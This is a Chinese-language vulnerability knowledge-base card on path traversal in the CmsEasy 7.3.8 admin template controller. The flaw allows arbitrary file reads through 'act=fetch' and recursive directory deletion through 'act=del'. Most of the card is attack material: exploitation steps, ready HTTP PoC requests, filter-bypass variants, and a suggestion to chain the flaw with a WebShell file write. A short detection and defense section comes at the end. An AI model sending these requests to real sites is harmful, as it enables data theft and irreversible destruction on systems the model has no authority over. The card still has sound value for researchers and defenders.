---
id: web-php-cmseasy-template-fetch-del-path-traversal-read-delete
title: CmsEasy 后台模板管理 fetch/del：id 与 tplname 未过滤 ../ 导致任意文件读取与递归目录删除
type: scenario
domain: web
path: web/php
technique: cmseasy-template-fetch-del-path-traversal
tags:
- php
- cmseasy
- cms
- path-traversal
- arbitrary-file-read
- arbitrary-file-delete
- template
- admin
cve: []
severity: medium
confidence: high
affected_versions: CmsEasy 7.3.8
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1215
  verified_at: '2026-12-14T04:57:21+08:00'
  notes: 已对照原文全文与 19 张图核对：图05/06 act=fetch 的 id=#header_html 与 id=../../robots.txt 读文件；图08/09 del_action 与 deleteDir 源码（ROOT/template 路径拼接、opendir/unlink/rmdir）与卡一致；图10 act=del 与 tplname=../../123 返回 302。affected_versions=CmsEasy 7.3.8 由原文审计版本与已修复说明明确。dedup 首候选为卡自身，其余为 7.7.7 不同入口（deleteimg/editcategorytemplate），--force 理由成立。未执行 PoC。
url: /docs/web/php/web-php-cmseasy-template-fetch-del-path-traversal-read-delete/
draft: false
kb_aliases:
- CmsEasy 模板任意文件读取
- case=template act=fetch
- tplname 路径穿越删除
- deleteDir 递归删除
- 模板管理路径穿越
- CmsEasy 任意文件操作
---

## 一句话结论

CmsEasy 后台模板管理控制器对模板路径参数不做过滤：`case=template&act=fetch` 的 `id` 被直接拼接后读取并回显模板文件，`id=../../robots.txt` 即可读取站点任意文件；`act=del` 的 `tplname` 被原样传给 `tool::deleteDir()`，函数内拼成 `ROOT.'/template/'.$path` 后递归 `opendir`/`unlink`/`rmdir`，`tplname=../../123` 即可递归删除模板目录之外的任意目录或文件。两者都是后台管理员会话下的路径穿越「任意文件操作」。

## 原理

- **统一入口与参数**：CmsEasy 按 `index.php?case=<控制器>&act=<方法>&admin_dir=admin` 分发，模板管理请求形如 `POST /index.php?case=template&act=fetch&admin_dir=admin&site=default`，参数由 `front::get()` 读取（即 `$_GET`），完全可控。
- **读取点（fetch）**：模板编辑界面通过 `act=fetch` 按 `id` 取模板文件内容回显（`id` 默认形如 `#header_html`）。服务端未对 `id` 做 `../`、绝对路径或基目录校验，把 `id` 直接拼进模板路径读取，因此 `id=../../robots.txt` 返回站点根目录 robots.txt 内容；按目录深度调整 `../` 可读配置文件、日志、其他模板等（原文未展示 fetch_action 源码，行为由 Burp 响应证实）。
- **删除点（del）**：`del_action()` 取 `$dirname = front::get('tplname')` 后直接调用 `tool::deleteDir($dirname)`；`deleteDir($path, $delDir = TRUE)` 内先执行 `$path = ROOT . '/template/' . $path;`，再 `opendir($path)` 遍历，子项为目录时递归 `delDirAndFile`，为文件时 `unlink`，最后 `rmdir($path)`。整条路径没有 `basename`、`realpath` 包含性检查或 `..` 过滤，`tplname` 中的 `../` 直接把基目录弹掉。
- **为什么算任意删除**：`ROOT/template/../../123` 解析到站点根目录之外的 `123`，`opendir` 成功即进入递归删除；对普通文件路径则走 `file_exists` + `unlink` 分支。删除深度只受 Web 进程权限与 `open_basedir` 限制。
- **版本说明**：原文审计版本为 CmsEasy 7.3.8（2019-12-30），作者称问题已上报并在后续版本修复；同控制器在后续版本仍有模板保存写文件问题（见 CVE-2021-42643），原文仅一句提及写功能也存在问题，未展开。

## 触发条件

- 拥有 CmsEasy 后台管理员会话（请求需带 `admin_dir=admin` 与登录 Cookie）。
- 目标版本存在未过滤的 `template` 控制器 `fetch`/`del` 动作（原文环境 CmsEasy 7.3.8）。
- Web 进程对目标文件/目录有读权限（fetch）或删除权限（del）；`open_basedir` 未限制跨目录访问。
- 删除操作不可逆，需先确认目标路径与备份；误删核心目录会导致站点不可用。

## 利用步骤

1. 登录后台，打开模板编辑界面，抓取 `case=template&act=fetch&admin_dir=admin&site=default` 请求，确认 `id` 参数可控。
2. 任意文件读取：把请求体改为 `id=../../robots.txt`（或 `id=../../config/...` 等），按目标路径深度调整 `../` 数量，响应直接返回文件内容。
3. 任意目录/文件删除：构造 `GET /index.php?case=template&act=del&tplname=../../123&admin_dir=admin&site=default`，`tplname` 指向 `ROOT/template/` 之外的目标；命中后响应 302 跳转回模板设置页。
4. 删除普通文件同理，只是 `deleteDir` 走 `file_exists` + `unlink` 分支；可重复请求删除多个目标。
5. 文件写入（原文未展开）：同一模板管理控制器的保存动作存在同类路径拼接问题，可参考 CVE-2021-42643 的 `act=save` 写 shell 手法组合利用。

## PoC

```http
# 任意文件读取：id 路径穿越，响应为 robots.txt 内容
POST /index.php?case=template&act=fetch&admin_dir=admin&site=default HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>; login_username=admin; login_password=<登录校验值>
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

&id=../../robots.txt
```

```http
# 任意目录递归删除：tplname 穿越到 template 之外
GET /index.php?case=template&act=del&tplname=../../123&admin_dir=admin&site=default HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>; login_username=admin; login_password=<登录校验值>

# 响应 302 -> /index.php?case=config&act=system&set=template&admin_dir=admin&site=default
```

关键服务端代码（原文恢复）：

```php
function del_action(){
    $dirname = front::get('tplname');
    tool::deleteDir($dirname);
    front::redirect(url('config/system/set/template',1));
}

function deleteDir($path, $delDir = TRUE){
    $path = ROOT . '/template/' . $path;
    $handle = opendir($path);
    if ($handle) {
        while (false !== ($item = readdir($handle))) {
            if ($item != "." && $item != "..")
                is_dir("$path/$item") ? delDirAndFile("$path/$item", $delDir) : unlink("$path/$item");
        }
        closedir($handle);
        if ($delDir) return rmdir($path);
    } else {
        if (file_exists($path)) { return unlink($path); }
        else { return FALSE; }
    }
}
```

## 变体与关联

- **同产品其他删除入口**：[[web-php-cmseasy-image-deleteimg-dir-traversal-file-delete]]（7.7.7 `image deleteimg` 的 `dir` 穿越单文件 unlink）、[[web-php-cmseasy-template-editcategorytemplate-module-name-unlink]]（7.7.7 `editcategorytemplate` 的 `module_name` 穿越 unlink）；本卡是 7.3.8 模板控制器的 `fetch`/`del`，且 `del` 是递归删除目录，入口与影响面不同。
- **同产品写入链**：[[web-php-rce-cmseasy-cve-2021-42643-template-save-file-write]]（7.7.5 模板保存 `sid` 穿越写 WebShell）；原文提到 7.3.8 的模板写功能也存在问题但未展开，可与本卡读取/删除组合。
- **变体**：`../` 数量随安装目录深度调整；`id`/`tplname` 可尝试 URL 编码、双重编码、绝对路径；若后续版本加了 `../` 过滤，可测试 `....//`、`..%2f` 等变形。
- **边界**：需要后台权限；删除依赖目标存在且有权限；`open_basedir` 限制跨目录；fetch 的 `id` 是否被模板后缀拼接需按版本实测。

## 检测与防御

- **代码层**：模板名/路径参数只允许白名单字符并用 `basename` 取值；拼接后 `realpath` 校验必须位于模板目录内；禁止把用户输入直接拼进 `file_get_contents`/`unlink`/`opendir` 路径。
- **权限层**：Web 进程只对必要目录有写/删权限，模板源码目录只读；后台与前台分权运行；对删除操作加二次确认与审计日志。
- **检测**：后台请求中出现 `id`/`tplname` 含 `../`、绝对路径、`%2e%2e` 等特征；模板目录或站点关键文件异常消失；fetch 请求返回非模板文件内容（配置、日志、`robots.txt` 等）。
- **加固**：升级到厂商修复版本；WAF 拦截模板控制器参数中的路径穿越；对站点目录做文件完整性监控。
